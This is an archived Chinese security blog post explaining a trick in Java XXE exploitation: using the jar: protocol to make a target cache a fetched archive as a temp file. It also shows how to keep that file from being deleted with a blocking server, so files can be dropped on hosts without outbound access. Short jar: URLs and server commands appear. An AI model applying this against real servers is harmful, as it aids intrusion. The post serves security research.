---
title: Java环境下xxe结合jar协议实现缓存
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2025/12/10/Java%E7%8E%AF%E5%A2%83%E4%B8%8Bxxe%E7%BB%93%E5%90%88jar%E5%8D%8F%E8%AE%AE%E5%AE%9E%E7%8E%B0%E7%BC%93%E5%AD%98
published_at: '2025-12-10'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- trick
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:14493b3789ebabd2e23e50ffef210327a0e2804c9797206f3db9e926b18a6a31
---

> **原文标题**：Java环境下xxe结合jar协议实现缓存
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2025/12/10/Java%E7%8E%AF%E5%A2%83%E4%B8%8Bxxe%E7%BB%93%E5%90%88jar%E5%8D%8F%E8%AE%AE%E5%AE%9E%E7%8E%B0%E7%BC%93%E5%AD%98>
> **发布日期**：2025-12-10 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2025

[trick ↗](/categories/trick/)

ON THIS PAGE

本文没有分节目录。

发布2025.12.10

更新2025.12.10

阅读**约 2 分钟**

标签**1**

前两天看到geoserver出来个新的xxe漏洞，就去看了一下，突然想去看看在java中的xxe除了http和file协议，还能利用什么协议，就找到了篇文章，学了一个小trick

文章链接：<https://1oecho.github.io/LfXdtONwu/>

jar协议URL格式：`jar:<url>!/{entry}`，其中`<url>`的位置又支持http协议和file协议，可以远程或本地读取jar文件，`{entry}`是我们想要从压缩包中读取的文件路径

```java
//本地
URL url = new URL("jar:file:///app.jar!/config.properties");
远程
URL url = new URL("jar:http://127.0.0.1/app.jar!/config.properties");
```

这里拿geoserver XXE的漏洞环境作为示例

当我们使用jar协议去处理jar包时，会将压缩包缓存到系统中的某个临时文件下,这里的临时文件写入到了`/usr/local/tomcat/temp/jar_cache1651234593392986925.tmp`中，解压缩后读取我们想要的文件

![Java环境下xxe结合jar协议实现缓存](./images/01.webp)

但是在读取后，就会将临时文件删除，我们可以使用以下这个工具，来达到临时文件持久化的目的

工具链接：<https://github.com/pwntester/BlockingServer>

使用如下命令，开启一个端口，将我们想要持久化缓存的文件名写到命令中

```java
javac BlockingServer.java
java BlockingServer 8000 test.zip
```

然后使用jar协议访问对应的ip与端口，我们这里就会接收到相关请求，并将临时文件持久化

```java
jar:http://10.68.1.134:8000/test.zip!/test.txt
```

![Java环境下xxe结合jar协议实现缓存](./images/02.webp)

这里我们就可以看到我们的临时文件并没有被删除，内容就是我们的ZIP文件或Jar文件

![Java环境下xxe结合jar协议实现缓存](./images/03.webp)

但是这个文件内容并不一定要遵循压缩包的格式，我们将压缩包内容改为`Jar Test File`，然后再进行Jar协议读取，可以看到也是可以进行临时缓存的

这样我们就可以在一些不出网的情况下，使用jar协议进行临时文件持久化到本地进行加载，提供了一种不出网的利用方式

![Java环境下xxe结合jar协议实现缓存](./images/04.webp)

但是这个临时文件的名字是随机的，想要获取到这个临时文件的文件名，就要配合目录遍历漏洞了，当然在一些XXE的情况下，XXE漏洞是可以利用jar协议进行目录遍历的，可以配合使用

![Java环境下xxe结合jar协议实现缓存](./images/05.webp)

[# trick](/tags/trick/)

[更新一篇
**JavaScript大小写特性**](/2025/12/10/JavaScript%E5%A4%A7%E5%B0%8F%E5%86%99%E7%89%B9%E6%80%A7/)
[更早一篇
**华夏ERP审计**](/2025/12/01/%E5%8D%8E%E5%A4%8FERP%E5%AE%A1%E8%AE%A1/)
